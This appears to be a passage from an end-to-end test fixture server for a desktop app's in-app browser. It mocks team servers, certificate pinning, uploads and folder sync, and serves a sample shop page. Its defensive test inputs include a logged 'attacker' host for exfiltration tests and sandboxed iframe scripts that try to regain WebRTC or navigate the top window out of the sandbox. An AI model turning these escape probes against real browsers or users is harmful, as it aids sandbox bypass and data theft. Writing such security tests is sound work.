// Fake team servers + a fixture website for the desktop e2e tests (run with Bun by playwright.config.ts).
//
//   acme  http://acme.localhost:19151   team page + /api/ws (browser.call / browser.result per shared/src/api/ws.ts)
//   beta  http://beta.localhost:19152   second team (partition isolation)
//   lan   http://lan.localhost:19156    announces an office address https://127.0.0.1:19154 (pinned certificate)
//   bad   http://bad.localhost:19157    announces https://127.0.0.1:19155 with the WRONG fingerprint
//   site  http://shop.test:19153 (= 127.0.0.1, "public" in tests) and http://nas.lan:19153 (= 127.0.0.1, an office
//         address); http://127.0.0.1:19153 itself is "this computer", which the in-app browser never opens
//   attacker  http://attacker.test:19158 (= 127.0.0.1, "public"): logs every full request URL (GET /__log), for the
//         exfiltration tests (exfil.spec.ts)
//
// file_upload (pane-upload.spec.ts): POST /test/upload {name, base64} keeps the bytes behind a single-use ticket, served
// once by GET /api/browser/uploads/:ticket to the signed-in team page's session (as the real server does).
// Test control (any team port): POST /test/call, GET /test/result, GET /test/acks, POST /test/cancel, POST /test/policy
// {allowAll} (Me.team.browserAllowAll: the team's "members can turn on 'Allow all websites'", settings.spec.ts).
// Ports are in component E's range (19150–19159).
import { createHash, randomBytes, X509Certificate } from 'node:crypto'
import { mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { readZipFile, storedZip } from '../src/main/sync/zip'
import type { ServerWebSocket } from 'bun'
import { uuidv7 } from '@mycel/shared'
import { AppBrowserResult as BrowserResult, ClientFrame, type AppBrowserCall as BrowserCall, type Me } from '@mycel/shared/api'

const HERE = import.meta.dir
const WORK = join(HERE, '.work')
mkdirSync(WORK, { recursive: true })

// ---------------------------------------------------------------- certificates (generated per run, never committed)
function makeCert(name: string): { cert: string; key: string; fingerprint: string } {
  const key = join(WORK, `${name}.key`)
  const crt = join(WORK, `${name}.crt`)
  const p = Bun.spawnSync([
    'openssl', 'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2',
    '-subj', `/CN=${name}.local`, '-addext', 'subjectAltName=IP:127.0.0.1,DNS:localhost', '-keyout', key, '-out', crt,
  ], { stderr: 'pipe' })
  if (p.exitCode !== 0) throw new Error(`openssl failed: ${p.stderr.toString()}`)
  const cert = readFileSync(crt, 'utf8')
  return { cert, key: readFileSync(key, 'utf8'), fingerprint: new X509Certificate(cert).fingerprint256 }
}
const good = makeCert('lan-good')
const bad = makeCert('lan-bad')

// ---------------------------------------------------------------- the fake web page bundle
const bundle = await Bun.build({ entrypoints: [join(HERE, 'fake-web.ts')], target: 'browser', format: 'esm' })
if (!bundle.success) throw new Error(bundle.logs.join('\n'))
const appJs = await bundle.outputs[0].text()

// ---------------------------------------------------------------- teams
interface Team {
  name: string
  port: number
  direct?: { port: number; announce: string }
  sockets: Map<string, ServerWebSocket<{ team: Team; windowId: string }>>
  results: Map<string, BrowserResult[]>
  acks: Map<string, number>
  waiters: Map<string, ((r: BrowserResult) => void)[]>
  seq: number
  lastWindow?: string
  /** windows whose page found the desktop bridge (fake-web.ts adds bridge=desktop to /api/ws) */
  bridged: Set<string>
  /** test clock skew: this server's clock runs skewMs ahead of the real one (health time and call deadlines) */
  skewMs: number
  /** POST /api/connect-info/lan-failure bodies the app sent */
  lanFailures: { code: string; csrf: boolean }[]
  /** GET /downloads/index.json requests: whether they carried the team session (update.spec.ts) */
  downloadHits: ('session' | 'none')[]
  /** Me.team.browserAllowAll (undefined: an older server without the policy) */
  browserAllowAll?: boolean
  /** GET /api/me requests that carried the team session (the app reads the policy there) */
  meHits: number
  meUnavailable?: boolean
  anonymousMeGate?: { wait: Promise<void>; release: () => void; hits: number }
  /** Me.team.autoMode (Auto mode's team value; absent: off) and Me.user.autoModeSet (auto-question.spec.ts) */
  autoMode?: 'allowed' | 'default'
  autoModeSet?: boolean
  /** PUT /api/ai-allowances/auto-mode bodies the app sent */
  autoPuts: { on: boolean }[]
}
const team = (name: string, port: number, direct?: Team['direct']): Team => ({ name, port, direct, sockets: new Map(), results: new Map(), acks: new Map(), waiters: new Map(), seq: 0, skewMs: 0, bridged: new Set(), lanFailures: [], downloadHits: [], meHits: 0, autoPuts: [] })
const TEAMS = [team('Acme', 19151), team('Beta', 19152), team('Lan', 19156, { port: 19154, announce: good.fingerprint }), team('Bad', 19157, { port: 19155, announce: good.fingerprint })]

let lanControl: (t: Team, up: boolean) => Promise<void> = async () => {}
/** file_upload tickets (any team port), single use */
const uploads = new Map<string, { bytes: Buffer; user: string }>()
/** terminal_files out: the bytes the desktop app sent, by ticket, and the window each ticket is for */
const terminalOut = new Map<string, Buffer>()
const outWindows = new Map<string, string>()
/** chats (by id) that are in the project "Demo" besides proj-* (POST /test/project-chat) */
const projectChats = new Set<string>()
/** chats with a title of their own (POST /test/chat-title): the title and whether it is a real name (Chat.titleNamed) */
const chatTitles = new Map<string, { title: string; titleNamed?: true }>()

/** A small folder sync for folder-sync.spec.ts (the real routes: server/src/routes/sync.ts), off until POST
 * /test/sync-on: other tests see an older server (404). One synced folder "projects/Demo"; each send or team change is
 * one point; `changes` lists what changed after a point. */
const syncFake = {
  on: false,
  files: new Map<string, Buffer>(),
  /** points, oldest first: what each changed */
  points: [] as { id: string; changed: Set<string>; deleted: Set<string> }[],
  sends: [] as { base: string | null; files: string[]; deletes: string[] }[],
  /** media and left-out folders the changes list names (POST /test/sync-extra) */
  extra: { media: [] as { path: string; size: number; sha256: string; version: number }[], leftOut: [] as string[] },
  /** the team folder the link names (POST /test/sync-folder; a private chat's is users/<id>/<sync>/<title>) */
  folder: 'projects/Demo',
  /** the changes list waits until released (POST /test/sync-hold, /test/sync-release), as a private chat's folder waits
   * on the real server behind the person's running commands (server/src/devenv/track.ts inProjectQueue) */
  hold: null as null | { wait: Promise<void>; release: () => void },
}
const syncHead = () => syncFake.points.at(-1)?.id ?? null
function syncPoint(changed: string[], deleted: string[]) {
  syncFake.points.push({ id: createHash('sha1').update(String(syncFake.points.length) + randomBytes(4).toString('hex')).digest('hex'), changed: new Set(changed), deleted: new Set(deleted) })
}
async function syncRoute(req: Request, url: URL): Promise<Response | null> {
  const p = url.pathname
  if (p === '/test/sync-on' && req.method === 'POST') { syncFake.on = true; return json({ ok: true }) }
  if (p === '/test/sync-hold' && req.method === 'POST') { let release = () => {}; const wait = new Promise<void>((ok) => { release = ok }); syncFake.hold = { wait, release }; return json({ ok: true }) }
  if (p === '/test/sync-release' && req.method === 'POST') { syncFake.hold?.release(); syncFake.hold = null; return json({ ok: true }) }
  if (p === '/test/sync-folder' && req.method === 'POST') { syncFake.folder = ((await req.json()) as { folder: string }).folder; return json({ ok: true }) }
  if (p === '/test/sync-off' && req.method === 'POST') { syncFake.on = false; syncFake.folder = 'projects/Demo'; syncFake.hold?.release(); syncFake.hold = null; syncFake.files.clear(); syncFake.points = []; syncFake.sends = []; syncFake.extra = { media: [], leftOut: [] }; return json({ ok: true }) }
  if (p === '/test/sync-put' && req.method === 'POST') {
    const b = (await req.json()) as { path: string; text?: string; delete?: true }
    if (b.delete) { syncFake.files.delete(b.path); syncPoint([], [b.path]) } else { syncFake.files.set(b.path, Buffer.from(b.text ?? '')); syncPoint([b.path], []) }
    return json({ ok: true })
  }
  if (p === '/test/sync-extra' && req.method === 'POST') { const b = (await req.json()) as { media?: { path: string; size: number }[]; leftOut?: string[] }; syncFake.extra = { media: (b.media ?? []).map((m) => ({ ...m, sha256: createHash('sha256').update(m.path).digest('hex'), version: 1 })), leftOut: b.leftOut ?? [] }; return json({ ok: true }) }
  if (p === '/test/sync-state') return json({ files: Object.fromEntries([...syncFake.files].map(([k, v]) => [k, v.toString()])), sends: syncFake.sends })
  if (p.startsWith('/api/sync/') && p.endsWith('/changes') && syncFake.hold) await syncFake.hold.wait
  if (!syncFake.on || !p.startsWith('/api/sync/')) return null
  if (p === '/api/sync/link' && req.method === 'POST') {
    if (req.headers.get('x-mycel-csrf') !== '1') return json({ error: { code: 'forbidden' } }, 403)
    return json({ syncId: '0193c0de-0000-7000-8000-00000000d5e0', mode: 'trina', folder: syncFake.folder, head: syncHead(), canSend: true, leftOut: [] })
  }
  if (p.endsWith('/changes')) {
    const since = url.searchParams.get('since')
    const from = since ? syncFake.points.findIndex((x) => x.id === since) + 1 : 0
    const changed = new Set<string>(), deleted = new Set<string>()
    for (const pt of syncFake.points.slice(from)) {
      for (const c of pt.changed) { changed.add(c); deleted.delete(c) }
      for (const d of pt.deleted) { deleted.add(d); changed.delete(d) }
    }
    const files = [...changed].filter((f) => syncFake.files.has(f))
    const list = { head: syncHead(), since: since ?? null, files: files.map((f) => ({ path: f, size: syncFake.files.get(f)!.length, sha256: createHash('sha256').update(syncFake.files.get(f)!).digest('hex'), exec: false })), deletes: [...deleted], media: syncFake.extra.media, leftOut: syncFake.extra.leftOut }
    const zip = storedZip([{ name: 'changes.json', data: Buffer.from(JSON.stringify(list)), exec: false }, ...files.map((f) => ({ name: `files/${f}`, data: syncFake.files.get(f)!, exec: false }))])
    return new Response(new Uint8Array(zip), { headers: { 'content-type': 'application/zip' } })
  }
  if (p.endsWith('/send') && req.method === 'POST') {
    const form = await req.formData()
    const meta = JSON.parse(String(form.get('meta'))) as { base: string | null; deletes: string[] }
    if (meta.base !== syncHead()) return json({ head: syncHead(), applied: [], conflicts: [], keptBoth: [], refused: [], needsCombine: { head: syncHead(), paths: [] } })
    const file = form.get('file') as File | null
    const sent: string[] = []
    if (file && file.size) {
      const dir = join(tmpdir(), `fake-sync-${randomBytes(4).toString('hex')}`)
      mkdirSync(dir, { recursive: true })
      const zf = join(dir, 'send.zip')
      writeFileSync(zf, Buffer.from(await file.arrayBuffer()))
      for (const e of readZipFile(zf, { max: () => 5 * 1024 * 1024, maxEntries: 5000 })) { syncFake.files.set(e.name, e.data); sent.push(e.name) }
      rmSync(dir, { recursive: true, force: true })
    }
    for (const d of meta.deletes) syncFake.files.delete(d)
    syncPoint(sent, meta.deletes)
    syncFake.sends.push({ base: meta.base, files: sent, deletes: meta.deletes })
    return json({ head: syncHead(), applied: [...sent, ...meta.deletes], conflicts: [], keptBoth: [], refused: [] })
  }
  return null
}
const uploadHits: { ticket: string; session: boolean }[] = []
const json = (v: unknown, status = 200, headers: Record<string, string> = {}) => new Response(JSON.stringify(v), { status, headers: { 'content-type': 'application/json', ...headers } })
const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;')

function teamPage(t: Team) {
  const art = `<script>parent.postMessage({ rtc: typeof RTCPeerConnection, bridge: typeof window.mycelDesktop }, '*')</script>`
  const escape = `<script>setTimeout(() => { location.href = 'http://127.0.0.1:19153/frame-escape' }, 30)</script>`
  // an artifact that tries to get WebRTC back from a fresh same-origin child frame or a blob/data child document
  const nested = `<body><script>
const out = {}
const f = document.createElement('iframe'); document.body.appendChild(f)
try { out.child = typeof f.contentWindow.RTCPeerConnection; out.childCanMake = (() => { try { new f.contentWindow.RTCPeerConnection(); return 'made' } catch (e) { return String(e).slice(0, 80) } })() } catch (e) { out.child = 'error: ' + String(e).slice(0, 120) }
try { out.childData = typeof f.contentWindow.RTCDataChannel } catch (e) { out.childData = 'error' }
try { out.media = typeof navigator.mediaDevices } catch (e) { out.media = 'error' }
const g = document.createElement('iframe'); g.srcdoc = '<script>parent.postMessage({ nestedSrcdoc: typeof RTCPeerConnection }, \\'*\\')<\\/script>'; document.body.appendChild(g)
addEventListener('message', (e) => { if (e.data && 'nestedSrcdoc' in e.data) { out.srcdoc = e.data.nestedSrcdoc; parent.postMessage({ nested: out }, '*') } })
</script></body>`
  return `<!doctype html><html><head><meta charset="utf-8"><title>${t.name}</title><script>addEventListener('message', (e) => { if (e.data && typeof e.data === 'object' && 'rtc' in e.data) window.__frame = e.data; if (e.data && typeof e.data === 'object' && 'nested' in e.data) window.__nested = e.data.nested })</script></head><body>
<h1 id="team">${t.name}</h1><p id="bridge"></p>
<a id="external" href="https://example.com/outside">outside</a>
<iframe id="art" sandbox="allow-scripts" srcdoc="${esc(art)}"></iframe>
<iframe id="nested" sandbox="allow-scripts" srcdoc="${esc(nested)}"></iframe>
<iframe id="escape" sandbox="allow-scripts allow-top-navigation-by-user-activation" srcdoc="${esc(escape)}"></iframe>
<script type="module" src="/app.js"></script></body></html>`
}

function sessionCookie(req: Request): string | null {
  const c = req.headers.get('cookie') ?? ''
  return /(?:^|;\s*)(?:__Host-sid|mycel-dev-sid)=([^;]+)/.exec(c)?.[1] ?? null
}

/** the person a test session belongs to: /test/login?user=<name> makes a session value "u-<name>.<uuid>" */
const sessionUser = (req: Request): string => /^u-([a-z0-9-]{1,40})\./.exec(sessionCookie(req) ?? '')?.[1] ?? 'owner'

function me(t: Team, user = 'owner'): Me {
  return {
    user: { id: user, username: user, name: user === 'owner' ? 'Owner' : user, email: null, role: 'owner', locale: 'ko', localeChoice: null, mustChangePassword: false, prefs: {} as Me['user']['prefs'], ...(t.autoModeSet ? { autoModeSet: true as const } : {}) },
    groups: [],
    team: { name: `${t.name} Team`, defaultLocale: 'ko', ...(t.browserAllowAll === undefined ? {} : { browserAllowAll: t.browserAllowAll }), ...(t.autoMode ? { autoMode: t.autoMode } : {}) },
    session: { id: uuidv7(), client: 'desktop', expiresAt: new Date(Date.now() + 86400_000).toISOString() },
    server: { version: '0.0.0-test', dev: true },
  }
}

function sendCall(t: Team, call: BrowserCall, windowId: string) {
  const ws = t.sockets.get(windowId)
  if (!ws) return false
  ws.send(JSON.stringify({ type: 'browser.call', seq: ++t.seq, at: Date.now(), data: { windowId, call } }))
  return true
}

async function teamFetch(t: Team, req: Request, server: { upgrade: (r: Request, o: { data: { team: Team; windowId: string } }) => boolean }, secure: boolean): Promise<Response | undefined> {
  const url = new URL(req.url)
  const p = url.pathname
  if (p === '/api/ws') {
    const windowId = url.searchParams.get('windowId') ?? ''
    if (!/^[A-Za-z0-9_-]{8,64}$/.test(windowId)) return new Response('bad windowId', { status: 400 })
    if (url.searchParams.get('bridge') === 'desktop') t.bridged.add(windowId)
    return server.upgrade(req, { data: { team: t, windowId } }) ? undefined : new Response('upgrade failed', { status: 400 })
  }
  if (p === '/') return new Response(teamPage(t), { headers: { 'content-type': 'text/html; charset=utf-8' } })
  if (p === '/app.js') return new Response(appJs, { headers: { 'content-type': 'text/javascript' } })
  // the artifact receiver as the real server sends it (server/src/routes/web-static.ts): an opaque origin even when it
  // is opened as the whole page, so the desktop bridge must not be there (QA TC-220)
  if (p === '/sandbox/frame') return new Response('<!doctype html><title>frame</title><p id="frame">frame</p>', { headers: { 'content-type': 'text/html; charset=utf-8', 'content-security-policy': 'sandbox allow-scripts' } })
  if (p === '/api/health') return json({ ok: true, version: '0.0.0-test', schema: { applied: 2, readerLevel: 1 }, uptimeSec: 1, time: new Date(Date.now() + t.skewMs).toISOString() })
  if (p === '/test/skew' && req.method === 'POST') {
    t.skewMs = Number(((await req.json()) as { ms?: number }).ms ?? 0)
    return json({ ok: true })
  }
  if (p === '/test/me-unavailable') { t.meUnavailable = url.searchParams.get('on') === '1'; return json({ ok: true }) }
  if (p === '/test/anonymous-me') {
    if (url.searchParams.get('mode') === 'hold') {
      t.anonymousMeGate?.release()
      let release!: () => void
      const wait = new Promise<void>(resolve => { release = resolve })
      t.anonymousMeGate = { wait, release, hits: 0 }
    } else if (url.searchParams.get('mode') === 'release') {
      t.anonymousMeGate?.release()
      t.anonymousMeGate = undefined
    }
    return json({ hits: t.anonymousMeGate?.hits ?? 0 })
  }
  // the terminal pane asks for the chat's project (terminal.spec.ts): a chat named proj-* is in the project "Demo"
  if (p.startsWith('/api/chats/')) {
    const id = decodeURIComponent(p.slice('/api/chats/'.length))
    const titled = chatTitles.get(id)
    return json({ id, title: titled ? titled.title : id.startsWith('untitled-') ? '' : id, ...(titled?.titleNamed ? { titleNamed: true } : {}), projectId: id.startsWith('proj-') || projectChats.has(id) ? '0193c0de-0000-7000-8000-00000000d3e0' : null })
  }
  if (p === '/api/projects/0193c0de-0000-7000-8000-00000000d3e0') return json({ id: '0193c0de-0000-7000-8000-00000000d3e0', name: 'Demo' })
  if (p === '/api/me') {
    if (!sessionCookie(req) && t.anonymousMeGate) {
      const gate = t.anonymousMeGate
      gate.hits++
      await gate.wait
    }
    if (t.meUnavailable) return json({ error: { code: 'unavailable', message: 'fixture unavailable' } }, 503)
    if (!sessionCookie(req)) return json({ error: { code: 'unauthorized', message: 'sign in' } }, 401)
    t.meHits++
    return json(me(t, sessionUser(req)))
  }
  if (p === '/test/policy' && req.method === 'POST') {
    const b = (await req.json()) as { allowAll?: boolean | null }
    t.browserAllowAll = typeof b.allowAll === 'boolean' ? b.allowAll : undefined
    return json({ ok: true, meHits: t.meHits })
  }
  if (p === '/test/me-hits') return json({ meHits: t.meHits })
  // Auto mode's team value and whether the person chose (auto-question.spec.ts); the app saves a choice with the PUT
  if (p === '/test/auto' && req.method === 'POST') {
    const b = (await req.json()) as { team?: 'allowed' | 'default' | null; set?: boolean }
    t.autoMode = b.team ?? undefined
    t.autoModeSet = !!b.set
    t.autoPuts = []
    return json({ ok: true })
  }
  if (p === '/test/auto-puts') return json({ puts: t.autoPuts })
  if (p === '/api/ai-allowances/auto-mode' && req.method === 'PUT') {
    if (!sessionCookie(req)) return json({ error: { code: 'unauthorized', message: 'sign in' } }, 401)
    const b = (await req.json()) as { on?: boolean }
    t.autoPuts.push({ on: b.on === true })
    t.autoModeSet = true
    return json({ ok: true })
  }
  if (p === '/api/connect-info') {
    if (!t.direct) return json({ error: { code: 'not_found', message: 'no direct connection' } }, 404)
    return json({ teamId: `team-${t.name.toLowerCase()}`, lanCertSha256: t.direct.announce, lanPort: t.direct.port, lanHosts: ['127.0.0.1'] })
  }
  if (p === '/api/connect-info/lan-failure' && req.method === 'POST') {
    t.lanFailures.push({ code: String(((await req.json()) as { code?: string }).code), csrf: req.headers.get('x-mycel-csrf') === '1' })
    return new Response(null, { status: 204 })
  }
  if (p === '/test/lan-failures') return json({ items: t.lanFailures })
  // the desktop apps the team offers (signed-in people only, like the real /downloads/): a newer Mac app
  if (p === '/downloads/index.json') {
    t.downloadHits.push(sessionCookie(req) ? 'session' : 'none')
    if (!sessionCookie(req)) return new Response('Sign in first\n', { status: 401 })
    return json({ items: [{ platform: 'windows', file: 'Team-AX-Setup-99.0.0-win-x64.exe', version: '99.0.0', size: 1, signed: false }, { platform: 'mac', file: 'Team-AX-99.0.0-mac-universal.dmg', version: '99.0.0', size: 1, signed: false }] })
  }
  if (p === '/test/downloads-hits') return json({ hits: t.downloadHits })
  // a slow file for download progress (downloads.spec.ts): `size` bytes in `chunks` pieces over `ms`, with its
  // Content-Length unless `unknown=1` (chunked, as Bun sends a stream body)
  if (p === '/test/slow-file') {
    const size = Number(url.searchParams.get('size') ?? 1000)
    const chunks = Math.max(1, Number(url.searchParams.get('chunks') ?? 10))
    const ms = Number(url.searchParams.get('ms') ?? 1000)
    const name = url.searchParams.get('name') ?? 'slow.pdf'
    const piece = Math.ceil(size / chunks)
    let sent = 0
    let timer: ReturnType<typeof setTimeout> | undefined
    const body = new ReadableStream<Uint8Array>({
      pull: (c) => new Promise<void>((done) => {
        timer = setTimeout(() => {
          const n = Math.min(piece, size - sent)
          if (n > 0) c.enqueue(new Uint8Array(n).fill(65))
          sent += n
          if (sent >= size) c.close()
          done()
        }, ms / chunks)
      }),
      cancel: () => clearTimeout(timer),
    })
    return new Response(body, { headers: { 'content-type': 'application/octet-stream', 'content-disposition': `attachment; filename="${name}"`, ...(url.searchParams.get('unknown') === '1' ? {} : { 'content-length': String(size) }) } })
  }
  if (p === '/test/logout') {
    return json({ ok: true }, 200, { 'set-cookie': secure ? '__Host-sid=; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=0' : 'mycel-dev-sid=; Path=/; HttpOnly; SameSite=Lax; Max-Age=0' })
  }
  if (p === '/test/login') {
    const user = url.searchParams.get('user')
    const v = user && /^[a-z0-9-]{1,40}$/.test(user) ? `u-${user}.${crypto.randomUUID()}` : crypto.randomUUID()
    // a 30-day cookie like the real server's (auth/service.ts sessionCookie): the sign-in survives an app restart
    return json({ value: v }, 200, { 'set-cookie': secure ? `__Host-sid=${v}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=2592000` : `mycel-dev-sid=${v}; Path=/; HttpOnly; SameSite=Lax; Max-Age=2592000` })
  }
  if (p === '/test/lan' && req.method === 'POST') {
    await lanControl(t, Boolean(((await req.json()) as { up?: boolean }).up))
    return json({ ok: true })
  }
  if (p === '/test/whoami') return json({ session: sessionCookie(req), secure })
  if (p === '/test/windows') return json({ windows: [...t.sockets.keys()], last: t.lastWindow ?? null, bridged: [...t.bridged].filter((w) => t.sockets.has(w)) })
  if (p === '/test/upload' && req.method === 'POST') {
    const b = (await req.json()) as { name: string; base64: string; user?: string }
    const bytes = Buffer.from(b.base64, 'base64')
    const ticket = randomBytes(32).toString('base64url')
    uploads.set(ticket, { bytes, user: b.user ?? 'owner' })
    return json({ ticket, name: b.name, size: bytes.length, sha256: createHash('sha256').update(bytes).digest('hex') })
  }
  if (p.startsWith('/api/browser/uploads/')) {
    const ticket = p.slice('/api/browser/uploads/'.length)
    const u = uploads.get(ticket)
    uploadHits.push({ ticket, session: !!sessionCookie(req) })
    if (!u || !sessionCookie(req) || sessionUser(req) !== u.user) return new Response('not found', { status: 404 })
    uploads.delete(ticket)
    return new Response(new Uint8Array(u.bytes), { headers: { 'content-type': 'application/octet-stream', 'cache-control': 'no-store', 'content-length': String(u.bytes.length) } })
  }
  if (p === '/test/upload-hits') return json({ hits: uploadHits })
  // terminal_files out (terminal-ai.spec.ts): one file per ticket through the signed-in page's session, with the CSRF
  // header a session's change needs (as the real server, routes/browser.ts terminalFileOut)
  if (p.startsWith('/api/terminal/files/') && req.method === 'PUT') {
    const ticket = p.slice('/api/terminal/files/'.length)
    if (!/^[A-Za-z0-9_-]{43}$/.test(ticket) || !sessionCookie(req) || terminalOut.has(ticket)) return new Response('not found', { status: 404 })
    if (!req.headers.get('x-mycel-csrf')) return json({ error: { code: 'csrf', message: 'csrf' } }, 403)
    // the window the call went to (as the real server: realtime/terminal-out.ts)
    const want = outWindows.get(ticket)
    if (want && req.headers.get('x-mycel-window') !== want) return new Response('not found', { status: 404 })
    const bytes = Buffer.from(await req.arrayBuffer())
    terminalOut.set(ticket, bytes)
    return json({ size: bytes.length, sha256: createHash('sha256').update(bytes).digest('hex') })
  }
  const synced = await syncRoute(req, url)
  if (synced) return synced
  if (p === '/test/chat-title' && req.method === 'POST') {
    const b = (await req.json()) as { id: string; title: string; titleNamed?: boolean }
    chatTitles.set(b.id, { title: b.title, ...(b.titleNamed ? { titleNamed: true as const } : {}) })
    return json({ ok: true })
  }
  if (p === '/test/project-chat' && req.method === 'POST') {
    projectChats.add(((await req.json()) as { id: string }).id)
    return json({ ok: true })
  }
  if (p === '/test/terminal-out') {
    const ticket = url.searchParams.get('ticket') ?? ''
    const b = terminalOut.get(ticket)
    return json({ base64: b ? b.toString('base64') : null })
  }
  if (p === '/test/call' && req.method === 'POST') {
    const b = (await req.json()) as { windowId?: string; tool: string; args?: Record<string, unknown>; callId?: string; turnId?: string; chatId?: string; deadlineMs?: number; user?: string | null; alwaysOff?: true; shared?: { chat: string }; window?: string }
    const windowId = b.windowId ?? t.lastWindow
    if (!windowId) return json({ error: 'no window connected' }, 409)
    if (b.tool === 'terminal_files' && b.window && Array.isArray(b.args?.out)) for (const o of b.args.out as { ticket: string }[]) outWindows.set(o.ticket, b.window)
    const call: BrowserCall = {
      callId: b.callId ?? crypto.randomUUID(),
      turnId: b.turnId ?? uuidv7(),
      // the terminal tools act on the tabs of this chat (terminal-ai.spec.ts)
      chatId: b.chatId ?? uuidv7(),
      tool: b.tool as BrowserCall['tool'],
      args: b.args ?? {},
      deadline: Date.now() + t.skewMs + (b.deadlineMs ?? 120_000),
      // the terminal tools: the person the call is for, and the team's Always switch off (terminal-ai.spec.ts)
      // (a terminal call names the signed-in person, 'owner' unless the test says another; null: an older server that
      // names nobody)
      ...(b.user === null ? {} : b.user ? { user: b.user } : b.tool.startsWith('terminal_') ? { user: 'owner' } : {}),
      ...(b.alwaysOff ? { alwaysOff: true as const } : {}),
      ...(b.shared ? { shared: b.shared } : {}),
      // terminal_files: the page's own window id (the real team page adds it, web/src/lib/browserRelay.ts)
      ...(b.window ? { window: b.window } : {}),
    }
    if (!sendCall(t, call, windowId)) return json({ error: 'window not connected' }, 409)
    return json({ callId: call.callId, turnId: call.turnId })
  }
  if (p === '/test/cancel' && req.method === 'POST') {
    const b = (await req.json()) as { callId: string; windowId?: string }
    const windowId = b.windowId ?? t.lastWindow!
    t.sockets.get(windowId)?.send(JSON.stringify({ type: 'browser.cancel', seq: ++t.seq, at: Date.now(), data: { windowId, callId: b.callId } }))
    return json({ ok: true })
  }
  if (p === '/test/result') {
    const callId = url.searchParams.get('callId') ?? ''
    const have = t.results.get(callId)
    if (have?.length) return json({ result: have[0], count: have.length, acks: t.acks.get(callId) ?? 0 })
    const r = await new Promise<BrowserResult | null>((resolve) => {
      const timer = setTimeout(() => resolve(null), Number(url.searchParams.get('waitMs') ?? 60_000))
      const list = t.waiters.get(callId) ?? []
      list.push((x) => (clearTimeout(timer), resolve(x)))
      t.waiters.set(callId, list)
    })
    return r ? json({ result: r, count: t.results.get(callId)?.length ?? 1, acks: t.acks.get(callId) ?? 0 }) : json({ error: 'timeout' }, 408)
  }
  if (p === '/test/acks') {
    const callId = url.searchParams.get('callId') ?? ''
    return json({ acks: t.acks.get(callId) ?? 0, results: t.results.get(callId)?.length ?? 0 })
  }
  return new Response('not found', { status: 404 })
}

const websocket = {
  open(ws: ServerWebSocket<{ team: Team; windowId: string }>) {
    const { team: t, windowId } = ws.data
    t.sockets.get(windowId)?.close(4409, 'replaced')
    t.sockets.set(windowId, ws)
    t.lastWindow = windowId
    ws.send(JSON.stringify({ type: 'hello', epoch: 'e2e', seq: t.seq, resumed: false, windowId, serverVersion: '0.0.0-test', pingIntervalMs: 20_000 }))
  },
  message(ws: ServerWebSocket<{ team: Team; windowId: string }>, msg: string | Buffer) {
    const t = ws.data.team
    const f = ClientFrame.safeParse(JSON.parse(String(msg)))
    if (!f.success) return
    if (f.data.type === 'browser.ack') t.acks.set(f.data.callId, (t.acks.get(f.data.callId) ?? 0) + 1)
    if (f.data.type === 'browser.result') {
      const r = BrowserResult.parse(f.data.result)
      const list = t.results.get(r.callId) ?? []
      list.push(r)
      t.results.set(r.callId, list)
      for (const w of t.waiters.get(r.callId) ?? []) w(r)
      t.waiters.delete(r.callId)
    }
  },
  close(ws: ServerWebSocket<{ team: Team; windowId: string }>) {
    const t = ws.data.team
    if (t.sockets.get(ws.data.windowId) === ws) t.sockets.delete(ws.data.windowId)
  },
}

/** the office (LAN) listeners; POST /test/lan {up} on a team port stops / restarts its listener (Wi-Fi changed) */
const lanServers = new Map<Team, ReturnType<typeof Bun.serve>>()
function startLan(t: Team) {
  if (!t.direct || lanServers.has(t)) return
  const c = t.direct.port === 19154 ? good : bad
  lanServers.set(t, Bun.serve({ port: t.direct.port, hostname: '127.0.0.1', idleTimeout: 0, tls: { cert: c.cert, key: c.key }, websocket, fetch: (req, server) => teamFetch(t, req, server, true) }))
}
lanControl = async (t, up) => {
  if (up) return startLan(t)
  // force-close the listener and its open connections (the page's WebSocket included); don't wait for them
  void lanServers.get(t)?.stop(true)
  lanServers.delete(t)
}

for (const t of TEAMS) {
  Bun.serve({ port: t.port, hostname: '127.0.0.1', idleTimeout: 0, websocket, fetch: (req, server) => teamFetch(t, req, server, false) })
  startLan(t)
}

// ---------------------------------------------------------------- fixture website
const hits = new Map<string, number>()
const page = (title: string, body: string) =>
  new Response(`<!doctype html><html><head><meta charset="utf-8"><title>${title}</title></head><body>${body}</body></html>`, { headers: { 'content-type': 'text/html; charset=utf-8' } })

Bun.serve({
  port: 19153,
  hostname: '127.0.0.1',
  fetch(req, server) {
    const url = new URL(req.url)
    const p = url.pathname
    hits.set(p, (hits.get(p) ?? 0) + 1)
    if (p === '/' || p === '/index.html') {
      return page(
        'Proto Shop',
        `<h1>Proto Shop</h1>
<label>상품 검색 <input id="q" type="search" placeholder="검색"></label>
<button id="add" onclick="count++; document.getElementById('cart').textContent = '장바구니 ' + count + '개'">장바구니 담기</button>
<p id="cart">장바구니 0개</p>
<form id="f"><label>이름 <input id="name" name="name"></label>
<label><input type="checkbox" id="agree" name="agree"> 동의</label>
<select id="ship" name="ship" aria-label="배송"><option value="std">일반</option><option value="fast">빠른 배송</option></select></form>
<label>비밀번호 <input id="pw" type="password" name="pw"></label>
<label>OTP <input id="otp" name="otp" autocomplete="current-password"></label>
<script>let count = 0; console.log('shop ready'); console.error('payment widget failed'); fetch('/data.json').then((r) => r.json()).then((d) => (window.data = d))</script>`,
      )
    }
    if (p === '/data.json') return json({ items: [1, 2, 3] })
    // file fields of every kind (pane-upload.spec.ts): what the page got is read back in the page (name, size, sha256)
    if (p === '/upload.html') {
      return page(
        'Upload form',
        `<h1>메일 쓰기</h1>
<section id="s-multi"><input type="file" id="multi" multiple aria-label="첨부 파일 여러 개"></section>
<section id="s-hidden"><div class="bar"><button id="attach" type="button" onclick="document.getElementById('hidden').click()">파일첨부</button><input type="file" id="hidden" multiple style="display:none"></div></section>
<section id="s-label"><label id="lab" style="display:inline-block;padding:8px;border:1px solid #888">이력서 올리기<input type="file" id="inlabel" style="opacity:0;width:1px;height:1px"></label></section>
<section id="s-one"><input type="file" id="one" aria-label="사진 한 장"></section>
<section id="s-drop"><div id="drop" role="region" aria-label="여기에 끌어다 놓기" style="width:320px;height:120px;border:2px dashed #888">여기에 끌어다 놓기</div></section>
